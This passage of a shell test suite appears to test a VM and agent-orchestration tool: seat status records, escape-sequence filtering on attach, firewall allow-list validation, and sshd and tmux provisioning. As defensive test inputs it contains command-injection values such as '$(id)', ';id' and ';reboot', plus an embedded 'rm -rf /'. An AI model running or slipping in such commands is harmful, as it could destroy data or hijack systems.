rm -f "$REC" && mkdir -p "$REC" && mkfifo "$REC/team-a.json"
herdr_team ''
HTIMEOUT=10 h rigs-up
expect "no seat off, a FIFO at the record: rigs up runs" '^exit=0$'
expect_not "no seat off, a FIFO at the record: removed" . <(ls -A "$REC")
rm -rf "$REC" && mkdir -p "$REC/team-a.json"
h rigs-up
expect "no seat off, a directory at the record: rigs up runs" '^exit=0$'
expect_not "no seat off, a directory at the record: no traceback" Traceback
rm -rf "$REC" "$WORK/home/.local/state/omarig/fifo" "$WORK/home/.local/state/omarig/dir"
rec "all but one, unquoted off" $'    seat_herdr_status:\n      dev.impl: off' '["dev-impl@team-a"]'
rec "quoted \"off\", on for another" $'    seat_herdr_status:\n      dev.review: "off"\n      dev.impl: on' '["dev-review@team-a"]'
rec "default only" $'    seat_herdr_status:\n      default: off' \
  '["dev-impl@team-a", "dev-review@team-a", "orch-lead@team-a", "spec-req@team-a"]'
rec "everything on: the record goes" $'    seat_herdr_status:\n      default: on' -
rec "default only" $'    seat_herdr_status:\n      default: off' \
  '["dev-impl@team-a", "dev-review@team-a", "orch-lead@team-a", "spec-req@team-a"]'
rec "the key removed: the record goes" '' -
herdr_team $'    seat_herdr_status:\n      dev.impl: off\n  - name: team-b\n    spec: rigs/example-team/rig.yaml\n    seat_herdr_status:\n      orch.lead: off'
h rigs-up
expect "two rigs: the first's record" '^\["dev-impl@team-a"\]$' "$REC/team-a.json"
expect "two rigs: the second's record" '^\["orch-lead@team-b"\]$' "$REC/team-b.json"
rm -rf "$REC"
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"team-a\",\"status\":\"running\"}]'
exit 0"
herdr_team $'    seat_herdr_status:\n      dev.impl: off'
h rigs-up
expect "a running rig: skipped" '==> team-a: already running, skipped'
expect "a running rig: its record is written too" '^\["dev-impl@team-a"\]$' "$REC/team-a.json"
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"}]'
exit 0"
rm -rf "$WORK/home/rigs" "$REC"
# The attach: a fake seat that rings, sets a window title ended by BEL (cut between two writes)
# and writes a CSI, then waits long enough for a status to arrive if one is sent.
mkdir -p "$ATT/bell"
cat >"$ATT/bell/rig" <<EOF
#!/bin/sh
case "\$1 \$2" in
  "status --json") echo '{"daemon":{"port":'"\$(cat '$ATT/port')"'}}' ;;
  "terminal attach")
    printf 'a\007b\033]0;tit'; sleep 0.3; printf 'le\007c\033[1mX\033[0m\007d'; sleep 1.5; printf ' end'; exit 0 ;;
esac
EOF
chmod +x "$ATT/bell/rig"
echo running >"$ATT/state"
mkdir -p "$REC"
printf '["dev@my-team"]' >"$REC/my-team.json"
: >"$ATT/state.log"
ATT_BIN="$ATT/bell" at dev@my-team
expect_not "attach, status off: not one OSC 7501 byte, no state=clear" '7501'
expect "attach, status off: the bell at ground is gone, the title and CSI arrive whole" \
  "'ab\\\\x1b\]0;title\\\\x07c\\\\x1b\[1mX\\\\x1b\[0md endexit=0"
expect_not "attach, status off: the daemon isn't asked" . "$ATT/state.log"
ATT_BIN="$ATT/bell" at other@my-team
expect "attach, another seat of the rig: its status as before" '\\x1b\]7501;state=working\\x1b'
# no7501: the attach's bytes without the status sequences, which may come between any two writes
no7501() { sed -E 's/\\x1b\]7501;[^\\]*\\x1b\\\\//g' "$OUT"; }
expect "attach, status on: every byte arrives, the bells too" \
  'a\\x07b\\x1b\]0;title\\x07c\\x1b\[1mX\\x1b\[0m\\x07d end' <(no7501)
rm -f "$REC/my-team.json"
ATT_BIN="$ATT/bell" at dev@my-team
expect "attach, no record: the status as before" '\\x1b\]7501;state=working:app=claude-code\\x1b'
expect "attach, no record: the bells as before" 'a\\x07b' <(no7501)
python3 -c 'import json; print(json.dumps(["dev@my-team"] + ["x%05d@my-team" % i for i in range(5000)]))' >"$WORK/big.json"
python3 -c 'print("[" * 60000)' >"$WORK/deep.json"
for bad in 'not json' '{"dev@my-team": true}' '["dev@my-team", "dev@my-team;id"]' big deep; do
  case "$bad" in
    big | deep) cp "$WORK/$bad.json" "$REC/my-team.json" ;;
    *) printf '%s' "$bad" >"$REC/my-team.json" ;;
  esac
  ATT_BIN="$ATT/bell" at dev@my-team
  expect "attach, damaged record ($bad): the status as before" '\\x1b\]7501;state=working:app=claude-code\\x1b'
  expect_not "attach, damaged record ($bad): no traceback" 'Traceback'
done
# A FIFO at the record's path: read without waiting for a writer, so it counts as no record.
rm -f "$REC/my-team.json" && mkfifo "$REC/my-team.json"
HOME="$WORK/home" python3 - "$WORK/opt/omarig-vm" <<'PY' >"$WORK/check.txt"
import importlib.machinery, sys, threading
vm = importlib.machinery.SourceFileLoader("omarig_vm", sys.argv[1]).load_module()
got = []
t = threading.Thread(target=lambda: got.append(vm.herdr_seats_off("my-team")), daemon=True)
t.start()
t.join(5)
print("fifo " + ("no record" if got == [set()] else "hangs" if t.is_alive() else repr(got)))
PY
expect "attach, a FIFO as the record: no wait, counts as no record" '^fifo no record$' "$WORK/check.txt"
rm -rf "$REC"
# The bell filter alone: one chunk and every split into two give the same bytes.
python3 - "$WORK/opt/omarig-vm" <<'PY' >"$WORK/check.txt"
import importlib.machinery, sys
vm = importlib.machinery.SourceFileLoader("omarig_vm", sys.argv[1]).load_module()
data = b"a\x07b\x1b]0;title\x07c\x1b[31m\x07d\x1bP q\x1b\\\xc3\xa9\x07\x1b]8;;x\x1b\\\x07e"
want = b"ab\x1b]0;title\x07c\x1b[31md\x1bP q\x1b\\\xc3\xa9\x1b]8;;x\x1b\\e"
whole = vm.EscapeTracker().strip_bell(data)
bad = []
for i in range(len(data) + 1):
    t = vm.EscapeTracker()
    if t.strip_bell(data[:i]) + t.strip_bell(data[i:]) != whole:
        bad.append(i)
plain = b"no bell \x1b]0;t"
print("whole " + ("right" if whole == want else repr(whole)))
print("splits " + ("same" if not bad else repr(bad)))
print("plain " + ("unchanged" if vm.EscapeTracker().strip_bell(plain) is plain else "changed"))
PY
expect "bell filter: only the bells at ground go" '^whole right$' "$WORK/check.txt"
expect "bell filter: the same in every split into two reads" '^splits same$' "$WORK/check.txt"
expect "bell filter: output without a bell is passed as it is" '^plain unchanged$' "$WORK/check.txt"
kill "$DAEMON_PID" 2>/dev/null
h attach 'dev@my-team;id'
expect "attach: invalid seat name refused" 'usage: omarig-vm attach <seat@rig>'
h attach dev@my-team --force
expect "attach: unknown option refused" 'usage: omarig-vm attach <seat@rig>'

echo "Template"
# The commented tools: examples in templates/team-rigs/rigs.yaml must pass validation.
rm -rf "$WORK/home/rigs" && cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
sed -i.bak -e '/^# tools:$/,/^$/ { s/^# tools:$/tools:/; s/^#   - \([^ ]*\).*/  - \1/ }' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "template's tool examples are valid" '^mise use -g --yes java@.* go@.* rust@.* dotnet@.* ruby@' "$CALLS"
rm -rf "$WORK/home/rigs" && cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
sed -i.bak -e 's/^# secrets:$/secrets:/' -e 's/^#  - \([A-Z][A-Z0-9_]*\).*/  - \1/' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "template's secrets example is valid" '^Note: secret [A-Z_]+ is not set'
rm -rf "$WORK/home/rigs" && cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
sed -i.bak -e 's/^    # seat_herdr_status:$/    seat_herdr_status:/' \
  -e 's/^    #   \(default: off\)/      \1/' -e 's/^    #   \(orch\.lead: on\)/      \1/' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "template's seat_herdr_status example: only the lead reports" \
  '^\["dev-impl@example-team", "dev-review@example-team", "spec-req@example-team"\]$' \
  "$WORK/home/.local/state/omarig/herdr-seats/example-team.json"
rm -rf "$WORK/home/.local/state/omarig/herdr-seats"
# Every Claude Code member of the example team names a model (an alias such as opus), OMARIG-112.
python3 -c '
import sys, yaml
spec = yaml.safe_load(open(sys.argv[1]))
for pod in spec["pods"]:
    for m in pod["members"]:
        if m.get("runtime") == "claude-code" and not str(m.get("model") or "").strip():
            print("template member %s.%s has no model" % (pod["id"], m["id"]))
print("checked")
' "$REPO_ROOT/templates/team-rigs/rigs/example-team/rig.yaml" >"$OUT" 2>&1
expect "template: every Claude member has a model" '^checked$'
expect_not "template: no member without a model" 'has no model|Traceback'

echo "Firewall exceptions (A4)"
# allow <value>: vm.env with PRIVATE_NET_ALLOW=<value> next to the helper, as setup writes it.
# allow <value> [<vm type>]: vm.env with PRIVATE_NET_ALLOW and VM_TYPE (default qemu, "" for none).
allow() { printf "PRIVATE_NET_ALLOW='%s'\nVM_TYPE='%s'\n" "$1" "${2-qemu}" >"$WORK/opt/vm.env"; }
allow ""
h firewall-allow
expect "empty: both sets empty" '^allow4$'
expect "empty: IPv6 set empty too" '^allow6$'
expect "empty: exit 0" '^exit=0$'
allow "192.0.2.10"
h firewall-allow
expect "one IPv4 address" '^allow4 192\.0\.2\.10$'
allow "198.51.100.0/24"
h firewall-allow
expect "an IPv4 network" '^allow4 198\.51\.100\.0/24$'
allow "2001:DB8::1 2001:db8:1::/48"
h firewall-allow
expect "IPv6 address and network, normalized" '^allow6 2001:db8::1, 2001:db8:1::/48$'
expect "IPv6 only: IPv4 set empty" '^allow4$'
allow "192.0.2.10,198.51.100.0/24 , 2001:db8::/32,, 192.0.2.11"
h firewall-allow
expect "commas and spaces mixed, per family" '^allow4 192\.0\.2\.10/31, 198\.51\.100\.0/24$'
expect "commas and spaces mixed: IPv6" '^allow6 2001:db8::/32$'
allow "10.0.0.0/8 10.1.0.0/16 10.1.2.3/32"
h firewall-allow
expect "overlapping entries merged (nft refuses overlaps in one set)" '^allow4 10\.0\.0\.0/8$'
h firewall-allow extra
expect "only - is accepted as an argument" 'firewall-allow: only - \(read the value from stdin\) is accepted'
expect "other argument: exit 1" '^exit=1$'
# doctor sends config.env's value on stdin; vm.env (from the last setup) doesn't count then.
h firewall-allow - <<<"198.51.100.0/25 198.51.100.128/25, 2001:db8::/32"
expect "stdin: merged like setup does (IPv4)" '^allow4 198\.51\.100\.0/24$'
expect "stdin: IPv6" '^allow6 2001:db8::/32$'
expect_not "stdin: vm.env ignored" '10\.0\.0\.0'
h firewall-allow - </dev/null
expect "stdin empty: both sets empty" '^allow4$'
h firewall-allow - <<<'10.0.0.1;reboot'
expect "stdin: hostile entry refused, not echoed" '^omarig-vm: PRIVATE_NET_ALLOW: an entry contains characters other than'
expect "stdin: hostile entry, exit 1" '^exit=1$'
for bad in 10.0.0.256 10.0.0.0/33 2001:db8::/129 10.1.2.3/8; do
  allow "192.0.2.1 $bad"
  h firewall-allow
  expect "$bad: refused" '^omarig-vm: PRIVATE_NET_ALLOW: "'"$(printf '%s' "$bad" | sed 's/[.]/\\./g')"'" (is not an IP address or CIDR network|has host bits set)'
  expect "$bad: exit 1, nothing printed for nft" '^exit=1$'
  expect_not "$bad: no partial set" '^allow'
done
expect "host bits: names the network" 'has host bits set \(the network is 10\.0\.0\.0/8\)'
for bad in 'git.example.com' '$(id)' '10.0.0.1;reboot' "$(printf '10.0.0.1\033[2J')"; do
  allow "$bad"
  h firewall-allow
  expect "hostile entry refused: one line naming the format" "^omarig-vm: PRIVATE_NET_ALLOW: an entry contains characters other than .*no host names\)$"
  expect "hostile entry: exit 1" '^exit=1$'
  expect_not "hostile entry: not echoed" 'example\.com|id\)|reboot|'"$(printf '\033')"
  expect_not "hostile entry: no traceback" 'Traceback'
done
# A newline can't reach the value: vm.env is read line by line, the rest is another line.
printf "PRIVATE_NET_ALLOW='192.0.2.1\nrm -rf /'\n" >"$WORK/opt/vm.env"
h firewall-allow
expect "newline in the value: only the first line counts" '^allow4 192\.0\.2\.1$'

echo "Firewall provisioning (vm/provision-system.sh, stubbed nft and systemctl)"
# The firewall block of provision-system.sh, with /etc in the sandbox; nft and systemctl log
# their calls (NFT_FAIL: nft refuses the file; the unit counts as active once restarted).
FW="$WORK/fw"
mkdir -p "$FW/etc/systemd/system"
cp "$REPO_ROOT/vm/omarig-firewall.nft" "$REPO_ROOT/vm/omarig-firewall.service" "$WORK/opt/"
sed -n '/^# Firewall: no path/,/^echo "==> System provisioning done"/p' "$REPO_ROOT/vm/provision-system.sh" \
  | sed -e "s|/etc/omarig|$FW/etc/omarig|g" -e "s|/etc/systemd/system|$FW/etc/systemd/system|g" >"$FW/block.sh"
stub nft "echo \"nft \$*\" >> '$CALLS'
case \"\$*\" in *-c*) cp \"\$3\" '$FW/checked'; [ -z \"\${NFT_FAIL:-}\" ] || { echo 'Error: syntax error'; exit 1; } ;; esac"
stub systemctl "echo \"systemctl \$*\" >> '$CALLS'
case \"\$1\" in restart) touch '$FW/active' ;; is-active) [ -e '$FW/active' ] ;; esac"
# same <name> <file> <file>: passes if both files are identical.
same() {
  if cmp -s "$2" "$3"; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"
  else FAIL=$((FAIL + 1)); printf '  FAIL  %s (%s and %s differ)\n' "$1" "$2" "$3"; fi
}
# p: run the firewall block; output in $OUT, calls in $CALLS
p() {
  : >"$CALLS"
  (cd "$WORK/opt" && PATH="$WORK/bin:/usr/bin:/bin" bash -c "set -euo pipefail; here='$WORK/opt'; . '$WORK/opt/vm.env'; . '$FW/block.sh'") >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- firewall block"; cat "$OUT" "$CALLS"; }
  return 0
}
allow ""
p
expect "no exceptions: installed" '^exit=0$'
expect "no exceptions: the message names none" 'private networks$'
expect "no exceptions: nft checked the rendered file first" '^nft -c -f ' "$CALLS"
expect "no exceptions: the unit is (re)started" '^systemctl restart omarig-firewall\.service$' "$CALLS"
same "no exceptions, QEMU: the repo's file without the vz lines, placeholders kept as comments" \
  <(grep -v '^ *# @@VZ@@ ' "$WORK/opt/omarig-firewall.nft") "$FW/etc/omarig/firewall.nft"
expect_not "QEMU: no accept for 192.168.5.2, so the host's 127.0.0.1:53 stays closed (A3)" \
  '^ *ip daddr 192\.168\.5\.2 .*accept' "$FW/etc/omarig/firewall.nft"
expect_not "QEMU: no vz marker left" '@@VZ@@' "$FW/etc/omarig/firewall.nft"
cp "$FW/etc/omarig/firewall.nft" "$FW/qemu.nft"
p
expect "second run: no restart (idempotent)" '^exit=0$'
expect_not "second run: no restart (idempotent)" 'restart' "$CALLS"
allow "192.0.2.10, 198.51.100.0/24 2001:db8::/32"
p
expect "exceptions: installed" '^exit=0$'
expect "exceptions: IPv4 set filled" '^    elements = \{ 192\.0\.2\.10, 198\.51\.100\.0/24 \}$' "$FW/etc/omarig/firewall.nft"
expect "exceptions: IPv6 set filled" '^    elements = \{ 2001:db8::/32 \}$' "$FW/etc/omarig/firewall.nft"
expect_not "exceptions: no placeholder left" '# @@ALLOW' "$FW/etc/omarig/firewall.nft"
expect "exceptions: rules reloaded" '^systemctl restart omarig-firewall\.service$' "$CALLS"
expect "exceptions: sets come before the chain, in their own blocks" '^  set allow4 \{$' "$FW/etc/omarig/firewall.nft"
expect "exceptions: the message lists the validated exceptions" '^==> Firewall: .*private networks, except 192\.0\.2\.10, 198\.51\.100\.0/24, 2001:db8::/32$'
cp "$FW/etc/omarig/firewall.nft" "$FW/before"
allow '192.0.2.10 $(id)'
p
expect "bad value: stops" '^exit=1$'
expect "bad value: names the setting and the fix" 'PRIVATE_NET_ALLOW.*The firewall was left unchanged; fix PRIVATE_NET_ALLOW in config\.env and run omarig setup\.$'
expect_not "bad value: nft and systemctl not called" 'nft|systemctl' "$CALLS"
same "bad value: installed file unchanged" "$FW/before" "$FW/etc/omarig/firewall.nft"
allow "192.0.2.99"
NFT_FAIL=1 p
expect "nft refuses the file: stops" '^exit=1$'
expect "nft refuses the file: says so, with nft's error" 'nft refused the firewall rules .*The firewall was left unchanged\.'
expect "nft refuses the file: names the validated exceptions" "nft refused the firewall rules with the exceptions '192\\.0\\.2\\.99'"
expect_not "nft refuses the file: no reload" 'restart' "$CALLS"
same "nft refuses the file: installed file unchanged" "$FW/before" "$FW/etc/omarig/firewall.nft"
echo "  DNS to 192.168.5.2 on vz only (A3)"
rm -rf "$FW/etc/omarig" "$FW/active"
allow "" qemu && p
cp "$FW/etc/omarig/firewall.nft" "$FW/qemu.nft"
allow "" vz
p
expect "vz, on an install rendered for QEMU: installed" '^exit=0$'
expect "vz: the rule is rendered once, uncommented" '^1$' \
  <(grep -cxF '    ip daddr 192.168.5.2 meta l4proto { udp, tcp } th dport 53 accept' "$FW/etc/omarig/firewall.nft")
expect "vz: the only accept for 192.168.5.2 is port 53" '^1$' <(grep -c 'ip daddr 192\.168\.5\.2 .*accept' "$FW/etc/omarig/firewall.nft")
expect "vz: after Lima's DNS redirect, before the host loopback reject" '^ok$' <(awk '
  /ct original ip daddr 192\.168\.5\.3 accept/ {a = NR} / th dport 53 accept$/ {b = NR}
  /ip daddr 192\.168\.5\.2 ct state new counter reject/ {c = NR}
  END {if (a && b && c && a < b && b < c) print "ok"}' "$FW/etc/omarig/firewall.nft")
expect "vz: only the rule and its comment differ from QEMU's file" '^5 5$' \
  <({ diff "$FW/qemu.nft" "$FW/etc/omarig/firewall.nft" | grep -c '^[<>]'
       diff "$FW/qemu.nft" "$FW/etc/omarig/firewall.nft" | grep -c '^>     #\|^>     ip daddr 192\.168\.5\.2 meta'; } | paste -sd' ')
expect_not "vz: no vz marker left" '@@VZ@@' "$FW/etc/omarig/firewall.nft"
expect "vz: nft checked the rendered file" '^nft -c -f ' "$CALLS"
same "vz: nft checked exactly the installed file" "$FW/checked" "$FW/etc/omarig/firewall.nft"
expect "vz, an existing install: setup reloads the rules itself" '^systemctl restart omarig-firewall\.service$' "$CALLS"
p
expect_not "vz, second run: no restart (idempotent)" 'restart' "$CALLS"
allow "192.0.2.10" vz && p
expect "vz with exceptions: the set filled and the DNS rule kept" '^2$' \
  <(grep -cxF -e '    elements = { 192.0.2.10 }' -e '    ip daddr 192.168.5.2 meta l4proto { udp, tcp } th dport 53 accept' "$FW/etc/omarig/firewall.nft")
allow "" qemu && p
same "back to QEMU: the rule is gone again" "$FW/qemu.nft" "$FW/etc/omarig/firewall.nft"
cp "$FW/etc/omarig/firewall.nft" "$FW/before"
for bad in "" "vz qemu" "kvm"; do
  allow "" "$bad" && p
  expect "VM_TYPE '$bad': stops" '^exit=1$'
  expect "VM_TYPE '$bad': names it and the fix" 'VM_TYPE in vm\.env is neither vz nor qemu\. The firewall was left unchanged; run omarig setup again\.'
  expect_not "VM_TYPE '$bad': nft and systemctl not called" 'nft|systemctl' "$CALLS"
  same "VM_TYPE '$bad': installed file unchanged" "$FW/before" "$FW/etc/omarig/firewall.nft"
done
rm -f "$WORK/opt/vm.env"

echo "SSH server provisioning (vm/provision-system.sh, stubbed sshd and systemctl)"
# The SSH block of provision-system.sh with /etc/ssh in the sandbox. sshd -t fails with SSHD_BAD;
# systemctl logs its calls and fails with RELOAD_BAD.
SSHD="$WORK/sshd"
mkdir -p "$SSHD/etc/ssh"
cp "$REPO_ROOT/vm/omarig-sshd.conf" "$WORK/opt/"
sed -n '/^# SSH server:/,/^# ── Agent user/p' "$REPO_ROOT/vm/provision-system.sh" \
  | sed "s|/etc/ssh|$SSHD/etc/ssh|g" >"$SSHD/block.sh"
stub sshd "echo \"sshd \$*\" >> '$CALLS'
[ -z \"\${SSHD_BAD:-}\" ] || { echo '$SSHD/etc/ssh/sshd_config.d/10-omarig.conf line 5: Bad configuration option'; exit 255; }"
stub systemctl "echo \"systemctl \$*\" >> '$CALLS'
[ -z \"\${RELOAD_BAD:-}\" ] || { echo 'Job for ssh.service failed.'; exit 1; }"
# ps_ssh: run the SSH block; output in $OUT, calls in $CALLS.
ps_ssh() {
  : >"$CALLS"
  (PATH="$WORK/bin:/usr/bin:/bin" bash -c "set -euo pipefail; here='$WORK/opt'; . '$SSHD/block.sh'") >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- SSH block"; cat "$OUT" "$CALLS"; }
  return 0
}
DROPIN="$SSHD/etc/ssh/sshd_config.d/10-omarig.conf"
printf 'PermitRootLogin no\n' >"$SSHD/etc/ssh/sshd_config"
ps_ssh
expect "no Include line: stops" '^exit=1$'
expect "no Include line: says what to add" "Add the line 'Include .*/etc/ssh/sshd_config\.d/\*\.conf' at its top, then run omarig setup\.$"
expect_not "no Include line: nothing installed or reloaded" 'sshd|systemctl' "$CALLS"
printf 'Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n' | sed "s|/etc/ssh|$SSHD/etc/ssh|" >"$SSHD/etc/ssh/sshd_config"
ps_ssh
expect "first run: installed" '^exit=0$'
expect "first run: the drop-in is the repo's file" '^MaxSessions 100$' "$DROPIN"
expect "first run: sshd -t checked it" '^sshd -t$' "$CALLS"
expect "first run: sshd reloaded, open connections kept" '^systemctl try-reload-or-restart ssh\.service$' "$CALLS"
expect "first run: says so" '^==> sshd: MaxSessions 100 \(connections that are already open keep their old limit until they close\)$'
ps_ssh
expect "second run: nothing to do" '^exit=0$'
expect_not "second run: no check, no reload, no message" 'sshd|systemctl' "$CALLS"
expect_not "second run: quiet" '==> sshd'
printf 'MaxSessions 7\n' >"$DROPIN"
SSHD_BAD=1 ps_ssh
expect "sshd refuses: stops" '^exit=1$'
expect "sshd refuses: says so, with sshd's error" 'sshd refused its config with .*10-omarig\.conf; the previous state was restored and sshd not reloaded\.'
expect "sshd refuses: sshd's own message shown" 'Bad configuration option'
expect "sshd refuses: the previous drop-in is back" '^MaxSessions 7$' "$DROPIN"
expect_not "sshd refuses: no reload" 'systemctl' "$CALLS"
rm -f "$DROPIN"
SSHD_BAD=1 ps_ssh
expect "sshd refuses a new drop-in: stops" '^exit=1$'
expect_not "sshd refuses a new drop-in: removed again" '.' <(ls "$SSHD/etc/ssh/sshd_config.d")
expect_not "no temp files left" 'tmp' <(ls -a "$SSHD/etc/ssh/sshd_config.d")
# A failed reload takes the file back, so the next run retries instead of finding nothing to do.
printf 'MaxSessions 7\n' >"$DROPIN"
RELOAD_BAD=1 ps_ssh
expect "reload fails: stops" '^exit=1$'
expect "reload fails: says so, with systemctl's error" 'Reloading sshd failed; .*10-omarig\.conf was put back as it was and sshd restarted, so the next omarig setup tries again\.'
expect "reload fails: systemctl's message shown" 'Job for ssh\.service failed'
expect "reload fails: the previous drop-in is back" '^MaxSessions 7$' "$DROPIN"
expect "reload fails: sshd restarted on the old file" '^systemctl restart ssh\.service$' "$CALLS"
expect_not "reload fails: no success line" '==> sshd'
ps_ssh
expect "after a failed reload: the next run installs and reloads" '^systemctl try-reload-or-restart ssh\.service$' "$CALLS"
expect "after a failed reload: the repo's file is in place" '^MaxSessions 100$' "$DROPIN"
rm -f "$DROPIN"
RELOAD_BAD=1 ps_ssh
expect_not "reload fails for a new drop-in: removed again" '.' <(ls "$SSHD/etc/ssh/sshd_config.d")

echo "tmux clipboard (OMARIG-126, A43: vm/omarig-tmux.conf with a real tmux, its provisioning stubbed)"
TCONF="$REPO_ROOT/vm/omarig-tmux.conf"
TSOCK="$WORK/tmux.sock"
# ts <args…>: tmux on the test's own server, never a seat's
ts() { env -u TMUX -u TMUX_TMPDIR tmux -S "$TSOCK" "$@"; }
# tclip: the server's set-clipboard value
tclip() { ts show-options -sv set-clipboard; }
# tkill: stops the test's server and prints gone once its process has ended (at most 2 s). kill-server
# returns before the server exits, and a start on the same socket in that moment reaches the exiting
# server ("server exited unexpectedly", OMARIG-130); tmux leaves the socket file, so the pid is the sign.
tkill() {
  local pid i
  pid=$(ts display-message -p '#{pid}') || { echo gone; return; }
  ts kill-server
  for i in $(seq 1 20); do
    kill -0 "$pid" 2>/dev/null || { echo gone; return; }
    sleep 0.1
  done
  echo "server $pid still running after 2 s"
}
if ! tver=$(tmux -V 2>/dev/null) || [ "$(printf '%s' "$tver" | sed -E 's/^tmux ([0-9]+).*/\1/')" -lt 3 ] 2>/dev/null; then
  echo "  note  tmux missing or older than 3.0 (${tver:-none}): the real-tmux cases are skipped"
else
  trap 'ts kill-server 2>/dev/null; rm -rf "$WORK"' EXIT
  ts -f "$TCONF" new-session -d -s t
  expect "the file: external at the start" '^external$' <(tclip)
  ts set-option -s set-clipboard on
  expect "OpenRig's command (set-option -s set-clipboard on): external again at once" '^external$' <(tclip)
  ts new-session -d -s t2
  ts set-option -s set-clipboard on
  expect "a new session and on again: external" '^external$' <(tclip)
  ts set-option -s copy-command foo
  ts set-option -s set-clipboard on
  expect "copy-command stays as it is set" '^foo$' <(ts show-options -sv copy-command)
  ts set-option -t t mouse on
  expect "a session option stays as it is set" '^on$' <(ts show-options -t t -v mouse)
  ts set-option -s set-clipboard off
  expect "off stays off" '^off$' <(tclip)
  ts source-file "$TCONF"
  ts source-file "$TCONF"
  expect "source-file twice: one hook" '^1$' <(ts show-hooks -g | grep -c '^after-set-option')
  expect "source-file: external again" '^external$' <(tclip)
  expect "the server is gone before the next one starts" '^gone$' <(tkill)
  grep -v '^set-hook' "$TCONF" >"$WORK/nohook.conf"
  ts -f "$WORK/nohook.conf" new-session -d -s t
  ts set-option -s set-clipboard on
  expect "negative control, the file without the hook: on stays on" '^on$' <(tclip)
  expect "the negative control's server is gone" '^gone$' <(tkill)
  trap 'rm -rf "$WORK"' EXIT
fi
# The block of provision-system.sh with /etc/tmux.conf in the sandbox; runuser runs its command after
# --, tmux answers set-clipboard from TMUX_NOW (unset: no server), its hook unless TMUX_NOHOOK is set,
# and logs a source-file.
TP="$WORK/tmuxprov"
mkdir -p "$TP/etc"
cp "$TCONF" "$WORK/opt/"
sed -n '/^# tmux clipboard:/,/^# Firewall:/p' "$REPO_ROOT/vm/provision-system.sh" \
  | sed "s|/etc/tmux.conf|$TP/etc/tmux.conf|g" >"$TP/block.sh"
stub runuser "echo \"runuser \$*\" >> '$CALLS'
while [ \"\$1\" != -- ]; do shift; done; shift; exec \"\$@\""
stub tmux "case \"\$1\" in
  show-options) [ -n \"\${TMUX_NOW:-}\" ] || exit 1; echo \"\$TMUX_NOW\" ;;
  show-hooks) [ -n \"\${TMUX_NOW:-}\" ] || exit 1; [ -n \"\${TMUX_NOHOOK:-}\" ] \\
    || echo 'after-set-option[0] if-shell -F \"#{==:#{set-clipboard},on}\" \"set -s set-clipboard external\"' ;;
  source-file) echo \"tmux \$*\" >> '$CALLS' ;;
esac"
# ps_tmux: run the tmux block; output in $OUT, calls in $CALLS.
ps_tmux() {
  : >"$CALLS"
  (PATH="$WORK/bin:/usr/bin:/bin" bash -c "set -euo pipefail; here='$WORK/opt'; agent=agent; . '$TP/block.sh'") >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- tmux block"; cat "$OUT" "$CALLS"; }
  return 0
}
TETC="$TP/etc/tmux.conf"
ps_tmux
expect "tmux block, no file, no server: runs" '^exit=0$'
expect "tmux block, no file: installed, the repo's file" '^set -s set-clipboard external$' "$TETC"
expect "tmux block: the file is the repo's, byte for byte" '^same$' <(cmp -s "$TCONF" "$TETC" && echo same)
expect "tmux block: says so in one line" '^==> tmux: .*/etc/tmux\.conf installed \(what seat panes show can.t write your clipboard\)$'
expect "tmux block: mode 0644" '^644$' <(stat -c %a "$TETC")
expect_not "tmux block, no server: nothing sourced" 'source-file' "$CALLS"
expect "tmux block: the server asked as the agent user" '^runuser -u agent -- env -u TMUX -u TMUX_TMPDIR tmux show-options -sv set-clipboard$' "$CALLS"
TMUX_NOW=on ps_tmux
expect "tmux block, second run with a server at on: runs" '^exit=0$'
expect_not "tmux block, second run: quiet" '.' <(grep -v '^exit=' "$OUT")
expect "tmux block, a server at on: the file sourced as the agent user" "^tmux source-file $TETC\$" "$CALLS"
for v in external off; do
  TMUX_NOW=$v ps_tmux
  expect_not "tmux block, a server at $v: nothing sourced, nothing said" 'source-file' "$CALLS"
  expect_not "tmux block, a server at $v: quiet" '.' <(grep -v '^exit=' "$OUT")
done
for v in external off; do
  TMUX_NOHOOK=1 TMUX_NOW=$v ps_tmux
  expect "tmux block, a server at $v whose hook was removed: the file sourced again" "^tmux source-file $TETC\$" "$CALLS"
  expect_not "tmux block, a server at $v whose hook was removed: quiet" '.' <(grep -v '^exit=' "$OUT")
done
printf '%s\n' '# my own tmux config' 'set -g mouse on' >"$TETC"
TMUX_NOW=on ps_tmux
expect "tmux block, a foreign file: setup goes on" '^exit=0$'
expect "tmux block, a foreign file: left as it was" '^set -g mouse on$' "$TETC"
expect_not "tmux block, a foreign file: not replaced" 'set-clipboard' "$TETC"
expect "tmux block, a foreign file: one line says what to add" \
  '^.*/etc/tmux\.conf exists and is not omarig.s, so the clipboard protection is not installed\. Add the two lines of vm/omarig-tmux\.conf to it, then run omarig setup\.$'
expect_not "tmux block, a foreign file: not sourced" 'source-file' "$CALLS"
{ echo '# my own tmux config'; grep -v '^#' "$TCONF"; echo 'set -g mouse on'; } >"$TETC"
cp "$TETC" "$WORK/tetc.before"
TMUX_NOW=on ps_tmux
expect "tmux block, a foreign file with both lines: runs" '^exit=0$'
expect_not "tmux block, a foreign file with both lines: silent" '.' <(grep -v '^exit=' "$OUT")
expect "tmux block, a foreign file with both lines: untouched" '^same$' <(cmp -s "$WORK/tetc.before" "$TETC" && echo same)
expect "tmux block, a foreign file with both lines: sourced at on" "^tmux source-file $TETC\$" "$CALLS"
rm -f "$TETC"
ln -s "$TCONF" "$TETC"
ps_tmux
expect "tmux block, a link at the path: not followed, not replaced" '^exit=0$'
